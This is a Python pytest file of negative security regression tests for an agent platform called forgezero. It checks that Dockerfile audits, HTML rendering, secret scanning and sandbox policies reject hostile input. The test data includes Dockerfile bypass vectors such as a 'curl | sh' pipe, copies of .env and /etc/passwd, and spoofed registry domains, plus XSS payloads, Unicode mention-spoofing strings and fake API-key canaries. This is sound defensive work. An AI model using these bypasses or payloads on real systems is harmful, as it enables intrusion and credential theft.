"""Negative security regression tests for SEC-17 through SEC-24 hardening."""

from __future__ import annotations

import json
import subprocess
from pathlib import Path
from types import SimpleNamespace

import pytest
from pydantic import ValidationError

from forgezero.agents.handoffs import HandoffEnvelope
from forgezero.agents.permissions import HandoffType
from forgezero.agents.roles import AgentRole
from forgezero.band.events import is_uuid_anchored_mention
from forgezero.inference.config import ALLOWED_API_ORIGIN, ALLOWED_MODEL, ALLOWED_PROVIDER
from forgezero.inference.gateway import _parse_retry_after, _sanitize_retry_after
from forgezero.planning.models import TaskDraftItem, TaskPlanDraft
from forgezero.planning.tracker import TaskTracker
from forgezero.rehearsal.orchestrator import _matches_expected_content
from forgezero.sandbox_policy import (
    SandboxConfigError,
    SandboxPolicy,
    is_privileged_user,
    validate_policy,
)
from forgezero.verification.service_verifier import (
    ServiceContainerVerifier,
    ServiceProbeSpec,
    audit_candidate_dockerfile,
)
from scripts.security.scan_security import run_security_scan
from scripts.submission import finalize_release as fr


def test_sec17_dockerfile_bypass_vectors_blocked() -> None:
    pinned = "python:3.13-slim@sha256:" + "a" * 64
    bypass_cases = {
        "syntax_directive": f"# syntax=evil.example/frontend:latest\nFROM {pinned}\nUSER 65532\n",
        "custom_escape": f"# escape=`\nFROM {pinned}\nUSER 65532\n",
        "multiline_copy_env": f"FROM {pinned}\ncOpY \\\n  .env /app/.env\nUSER 65532\n",
        "multiline_pipe_sh": f"FROM {pinned}\nrUn curl https://x | \\\n  sh\nUSER 65532\n",
        "multiline_user_zero": f"FROM {pinned}\nuSeR \\\n  0\n",
        "user_plus_zero": f"FROM {pinned}\nUSER +0\n",
        "user_double_zero_gid": f"FROM {pinned}\nUSER 00:1000\n",
        "user_root_wheel": f"FROM {pinned}\nUSER root:wheel\n",
        "user_gid_zero": f"FROM {pinned}\nUSER 1000:0\n",
        "user_gid_root": f"FROM {pinned}\nUSER 1000:root\n",
        "user_env_var": f"FROM {pinned}\nUSER $APP_USER\n",
        "multistage_missing_user": (
            f"FROM {pinned} AS b\nUSER 65532\nFROM {pinned}\nCOPY app.py /\n"
        ),
        "external_copy_from": (
            f"FROM {pinned}\nCOPY --from=alpine:3.19 /etc/passwd /x\nUSER 65532\n"
        ),
        "mount_secret": f"FROM {pinned}\nRUN --mount=type=secret,id=k cat /x\nUSER 65532\n",
        "mount_ssh": f"FROM {pinned}\nRUN --mount=type=ssh ls\nUSER 65532\n",
        "mount_bind": f"FROM {pinned}\nRUN --mount=type=bind,source=.,target=/x ls\nUSER 65532\n",
        "network_host": f"FROM {pinned}\nRUN --network=host id\nUSER 65532\n",
        "onbuild": f"FROM {pinned}\nONBUILD RUN id\nUSER 65532\n",
        "shell_override": f'FROM {pinned}\nSHELL ["/bin/sh", "-c"]\nUSER 65532\n',
        "healthcheck": f"FROM {pinned}\nHEALTHCHECK CMD id\nUSER 65532\n",
        "add_tar": f"FROM {pinned}\nADD bundle.tar.gz /app/\nUSER 65532\n",
        "add_git": f"FROM {pinned}\nADD git://example.com/repo.git /app\nUSER 65532\n",
        "arg_secret": f"FROM {pinned}\nARG AUTH_TOKEN=abc\nUSER 65532\n",
        "env_multi_secret": f"FROM {pinned}\nENV FOO=bar MY_CREDENTIAL=123\nUSER 65532\n",
        "spoofed_base_domain": "FROM python:3.13-slim.evil.com/pwn\nUSER 65532\n",
        "base_latest": "FROM python:3.13-slim:latest\nUSER 65532\n",
        "malformed_digest": "FROM python:3.13-slim@sha256:deadbeef\nUSER 65532\n",
    }
    for name, df in bypass_cases.items():
        res = audit_candidate_dockerfile(df)
        assert res.passed is False, f"Expected audit failure for {name}, got {res}"

    # Legitimate pinned multi-stage Dockerfile with internal stage alias succeeds
    valid_ms = (
        f"FROM {pinned} AS builder\n"
        "COPY app.py /build/app.py\n"
        f"FROM {pinned}\n"
        "COPY --from=builder /build/app.py /app/app.py\n"
        "USER 65532:65532\n"
        'CMD ["python", "/app/app.py"]\n'
    )
    ok_res = audit_candidate_dockerfile(valid_ms)
    assert ok_res.passed is True, ok_res.issues


def test_sec17_docker_build_passes_network_none(tmp_path: Path) -> None:
    snap = tmp_path / "snap"
    snap.mkdir()
    (snap / "Dockerfile").write_text(
        "FROM python:3.13-slim@sha256:" + "b" * 64 + "\nCOPY a.py /a.py\nUSER 65532:65532\n",
        encoding="utf-8",
    )
    (snap / "a.py").write_text("print('ok')\n", encoding="utf-8")
    seen: list[list[str]] = []

    def fake_runner(argv: list[str], **_kwargs: object) -> subprocess.CompletedProcess[bytes]:
        seen.append(argv)
        if argv[:2] == ["docker", "exec"]:
            payload = {"status": 200, "times_ms": [1.0], "body": "ok"}
            return subprocess.CompletedProcess(argv, 0, json.dumps(payload).encode("utf-8"), b"")
        return subprocess.CompletedProcess(argv, 0, b"ok\n", b"")

    verifier = ServiceContainerVerifier(
        policy=SandboxPolicy(allow_execution=True),
        runner=fake_runner,
    )
    res = verifier.verify_service(
        run_id="svc-sec17",
        snapshot_dir=snap,
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8080/health")],
        startup_wait_seconds=0.0,
        allow_audited_dockerfile=True,
    )
    assert res.status == "PASSED"
    build_cmd = next(cmd for cmd in seen if cmd[:2] == ["docker", "build"])
    assert "--pull=false" in build_cmd
    assert "--network=none" in build_cmd


def test_sec18_deck_csp_xss_escape_and_cover_path_guard() -> None:
    deck = fr.render_printable_deck_html(
        reports={},
        usage_data={},
        stage_reached_label="<script>alert(1)</script>",
        cover_relpath="javascript:alert(1)",
        public_repo_url='https://github.com/org/repo" onclick="alert(1)',
    )
    assert "Content-Security-Policy" in deck
    assert "default-src 'none'" in deck
    assert "<script>alert(1)</script>" not in deck
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in deck
    assert "javascript:alert(1)" not in deck
    assert "<img " not in deck


def test_sec19_harness_usage_json_rejects_oversize_and_secret(tmp_path: Path) -> None:
    bundle = tmp_path / "bundle"
    bundle.mkdir()
    (bundle / "README.md").write_text("hi\n", encoding="utf-8")
    (bundle / "FACTORY.md").write_text("hi\n", encoding="utf-8")
    (bundle / "usage.json").write_text(
        json.dumps({"provider": "groq", "model": "openai/gpt-oss-20b", "actual_billed_usd": None}),
        encoding="utf-8",
    )
    (bundle / "mandates").mkdir()
    (bundle / "CHECKSUMS.sha256").write_text("", encoding="utf-8")

    huge = tmp_path / "huge.json"
    huge.write_text("{" + (" " * 2_000_050) + "}", encoding="utf-8")
    res_huge = fr.finalize_release(
        workspace_root=tmp_path,
        source_bundle=bundle,
        output_dir=tmp_path / "pub",
        harness_usage_json=huge,
        dry_run=True,
    )
    assert res_huge["harness_usage_status"] == "INVALID"
    assert "harness_usage_json_exceeds_size_limit" in res_huge["hard_blockers"]

    canary = "gsk" + "_" + ("Q" * 36)
    secret_hu = tmp_path / "sec_hu.json"
    secret_hu.write_text(json.dumps({"tok": canary}), encoding="utf-8")
    res_sec = fr.finalize_release(
        workspace_root=tmp_path,
        source_bundle=bundle,
        output_dir=tmp_path / "pub",
        harness_usage_json=secret_hu,
        dry_run=True,
    )
    assert res_sec["harness_usage_status"] == "INVALID"
    assert "harness_usage_json_secret_detected" in res_sec["hard_blockers"]
    assert canary not in json.dumps(res_sec)


def test_sec20_retry_after_rejects_nan_inf_and_caps_huge_values() -> None:
    assert _sanitize_retry_after(float("nan")) is None
    assert _sanitize_retry_after(float("inf")) is None
    assert _sanitize_retry_after(float("-inf")) is None
    assert _sanitize_retry_after(True) is None
    assert _sanitize_retry_after("999") is None
    assert _sanitize_retry_after(99999999.0) == 60.0

    for bad_hdr in ("nan", "inf", "-inf", "not-a-number"):
        fake_exc = SimpleNamespace(response=SimpleNamespace(headers={"retry-after": bad_hdr}))
        assert _parse_retry_after(fake_exc) is None  # type: ignore[arg-type]
    huge_exc = SimpleNamespace(response=SimpleNamespace(headers={"retry-after": "99999999"}))
    assert _parse_retry_after(huge_exc) == 60.0  # type: ignore[arg-type]


def test_sec21_sandbox_policy_rejects_privileged_user_variants() -> None:
    for bad_user in ("", "root", "0", "+0", "00", "0:0", "00:1000", "root:wheel", "1000:0", "$UID"):
        assert is_privileged_user(bad_user) is True
        with pytest.raises(SandboxConfigError):
            validate_policy(SandboxPolicy(user=bad_user))
    assert is_privileged_user("65532:65532") is False


def test_sec22_scan_security_scans_official_run_and_supports_strict_all(tmp_path: Path) -> None:
    off_dir = tmp_path / ".forgezero" / "official_run" / "run1"
    off_dir.mkdir(parents=True)
    canary = "gsk" + "_" + ("M" * 34)
    (off_dir / "leak.json").write_text(json.dumps({"k": canary}), encoding="utf-8")
    rep = run_security_scan(workspace_root=tmp_path, mode="working-tree", fail_on="high")
    assert rep["real_secret_findings"] >= 1
    assert rep["status"] == "FINDINGS_BLOCKED"
    assert canary not in json.dumps(rep)

    # Synthetic-only tests/ finding passes default mode, fails --strict-all
    clean_root = tmp_path / "clean_repo"
    (clean_root / "tests").mkdir(parents=True)
    (clean_root / "tests" / "test_fake.py").write_text(f'KEY = "{canary}"\n', encoding="utf-8")
    rep_def = run_security_scan(workspace_root=clean_root, mode="working-tree", fail_on="high")
    assert rep_def["real_secret_findings"] == 0
    assert rep_def["status"] == "PASS_WITH_FINDINGS"
    rep_strict = run_security_scan(
        workspace_root=clean_root, mode="working-tree", fail_on="high", strict_all=True
    )
    assert rep_strict["status"] == "FINDINGS_BLOCKED"


def test_mention_spoofing_and_workflow_freeze_invariants() -> None:
    self_id = "058108d8-1835-4069-90f9-f7a70c25d429"
    other_id = "ab83d48a-5db6-4a34-8161-b29c0e42d01f"

    assert _matches_expected_content(f"@[[{self_id}]] hello", "hello", self_id) is True
    assert _matches_expected_content(f"@[[{other_id}]] hello", "hello", self_id) is False
    assert (
        _matches_expected_content(f"@[[{self_id}]] @[[{self_id}]] hello", "hello", self_id) is False
    )
    assert _matches_expected_content(f"\u202e@[[{self_id}]] hello", "hello", self_id) is False
    assert _matches_expected_content(f"\u200b@[[{self_id}]] hello", "hello", self_id) is False

    assert (
        is_uuid_anchored_mention(
            (other_id,),
            "@forgezero_atlas spoof",
            self_agent_id=self_id,
            self_agent_name="forgezero_atlas",
        )
        is False
    )

    # Workflow-freeze invariants
    assert SandboxPolicy().allow_execution is False
    assert ALLOWED_PROVIDER == "groq"
    assert ALLOWED_MODEL == "openai/gpt-oss-20b"
    assert ALLOWED_API_ORIGIN == "https://api.groq.com"
    env = HandoffEnvelope(
        handoff_id="h-001",
        correlation_id="c-001",
        hop_count=1,
        handoff_type=HandoffType.TASK_ASSIGNMENT,
        from_role=AgentRole.ATLAS,
        to_role=AgentRole.FORGE,
        summary="Test coordination default",
    )
    assert env.coordination_only is True

    draft = TaskPlanDraft(
        summary="Security freeze plan",
        tasks=[
            TaskDraftItem(
                task_id="T-001",
                title="Do task",
                description="Implement module cleanly.",
                owner=AgentRole.FORGE,
                acceptance_criteria=["Works"],
            )
        ],
    )
    tracker = TaskTracker(draft.to_task_plan(plan_id="p-sec", goal="Verify SENTINEL-only rule"))
    tracker.refresh_ready()
    tracker.assign_task("T-001", AgentRole.FORGE, actor=AgentRole.ATLAS)
    tracker.start_task("T-001", actor=AgentRole.FORGE)
    tracker.submit_task("T-001", commit_sha="a" * 40, notes="done", actor=AgentRole.FORGE)
    with pytest.raises((PermissionError, ValueError, RuntimeError)):
        tracker.record_verification("T-001", passed=True, notes="nope", verifier=AgentRole.FORGE)
    with pytest.raises(ValidationError):
        ServiceProbeSpec(url="http://127.0.0.1@evil.example:8080/")


def test_sec23_doctor_scrubs_host_env(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    from scripts.ops import doctor as doc

    captured: list[dict[str, str]] = []
    canary = "gsk" + "_" + ("K" * 32)
    monkeypatch.setenv("GROQ_API_KEY", canary)
    monkeypatch.setenv("BAND_USER_API_KEY", "band_fake_value")

    orig_run = subprocess.run

    def fake_run(argv: list[str], **kwargs: object) -> subprocess.CompletedProcess[bytes]:
        captured.append(dict(kwargs.get("env") or {}))  # type: ignore[arg-type]
        return subprocess.CompletedProcess(argv, 0, b"ok\n", b"")

    monkeypatch.setattr(doc.subprocess, "run", fake_run)
    monkeypatch.setattr(doc.shutil, "which", lambda _name: "C:\\bin\\tool.exe")
    doc.run_doctor(workspace_root=tmp_path, check_docker=True)
    monkeypatch.setattr(doc.subprocess, "run", orig_run)
    assert captured
    for env in captured:
        assert "GROQ_API_KEY" not in env
        assert "BAND_USER_API_KEY" not in env


def test_sec24_official_rooms_reserved() -> None:
    from scripts.submission import run_official_challenge as roc

    for name in (
        "forgezero official exposure 2026",
        "forgezero official exposure 2026a",
        "forgezero official exposure 2026 r2",
        "forgezero official exposure 2026 r6",
    ):
        assert name in roc.RESERVED_ROOM_NAMES


def test_sec18_finalize_refuses_to_resign_tampered_bundle(tmp_path: Path) -> None:
    bundle = tmp_path / "bundle"
    (bundle / "mandates").mkdir(parents=True)
    (bundle / "README.md").write_text("clean\n", encoding="utf-8")
    (bundle / "FACTORY.md").write_text("clean\n", encoding="utf-8")
    (bundle / "usage.json").write_text(
        json.dumps({"provider": "groq", "model": "openai/gpt-oss-20b", "actual_billed_usd": None}),
        encoding="utf-8",
    )
    (bundle / "CHECKSUMS.sha256").write_text("0" * 64 + "  README.md\n", encoding="utf-8")
    res = fr.finalize_release(
        workspace_root=tmp_path,
        source_bundle=bundle,
        output_dir=tmp_path / "pub",
    )
    assert res["final_status"] == "BLOCKED_SECURITY_OR_INTEGRITY"
    assert any(b.startswith("bundle:tampered:") for b in res["hard_blockers"])
    # Checksum file must NOT have been silently overwritten
    assert (bundle / "CHECKSUMS.sha256").read_text(encoding="utf-8").startswith("0" * 64)
